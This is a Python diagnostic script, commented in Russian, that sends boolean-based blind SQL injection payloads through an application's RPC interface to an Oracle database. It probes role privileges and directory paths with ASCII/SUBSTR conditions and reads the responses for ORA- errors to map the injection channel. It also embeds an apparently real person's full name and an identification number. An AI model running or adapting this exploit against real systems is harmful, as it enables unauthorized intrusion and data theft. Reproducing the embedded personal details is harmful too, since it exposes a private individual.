"""Диагностика канала: сырой ответ приложения на несколько проб.

Показывает, что именно приложение возвращает на границе лимита поля и на
условиях со скалярными подзапросами по словарям — без чтения данных.

    python3 probe_diag.py
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, request  # noqa: E402

UNP = '100682474'
FIO = 'Лесковская Тамара Афанасьевна'

CASES = [
    ('anchor: MIN(ROLE)', "anchor",
     "ASCII(SUBSTR((SELECT MIN(ROLE) FROM USER_ROLE_PRIVS),1))BETWEEN 1 AND 255"),
    ('or: MIN(ROLE)', "or",
     "ASCII(SUBSTR((SELECT MIN(ROLE) FROM USER_ROLE_PRIVS),1))BETWEEN 1 AND 255"),
    ('or: MIN(ROLE) без ASCII', "or",
     "(SELECT MIN(ROLE) FROM USER_ROLE_PRIVS) IS NOT NULL"),
    ('or: COUNT ROLE', "or",
     "(SELECT COUNT(*) FROM USER_ROLE_PRIVS) BETWEEN 4 AND 20"),
    ('or: MIN(DIRECTORY_PATH)', "or",
     "ASCII(SUBSTR((SELECT MIN(DIRECTORY_PATH) FROM ALL_DIRECTORIES),1))BETWEEN 1 AND 255"),
    ('or: MIN(DIRECTORY_PATH) есть', "or",
     "(SELECT MIN(DIRECTORY_PATH) FROM ALL_DIRECTORIES) IS NOT NULL"),
    ('anchor: MIN(DIRECTORY_PATH)', "anchor",
     "ASCII(SUBSTR((SELECT MIN(DIRECTORY_PATH) FROM ALL_DIRECTORIES),1))BETWEEN 1 AND 255"),
]


def payload_for(mode, cond):
    if mode == 'anchor':
        return "%s'AND(%s)--" % (UNP, cond)
    return "x'OR(%s)--" % cond


def main():
    for label, mode, cond in CASES:
        payload = payload_for(mode, cond)
        size = len(payload.encode('utf-8'))
        frame = build_frame(FIO, payload)
        try:
            status, body, elapsed = request(frame, timeout=90)
        except Exception as exc:  # noqa: BLE001
            print('%-26s %3d B  ошибка: %s' % (label, size, str(exc)[:60]))
            continue
        text = body.decode('utf-8', 'replace')
        ok = '//OK[' in text
        exc = 'ActionException' in text
        err = ''
        for marker in ('ORA-', 'ActionException'):
            i = text.find(marker)
            if i >= 0:
                err = text[i:i + 70].replace('\n', ' ')
                break
        print('%-26s %3d B  http=%s ok=%s exc=%s %s' %
              (label, size, status, ok, exc, err))


if __name__ == '__main__':
    main()
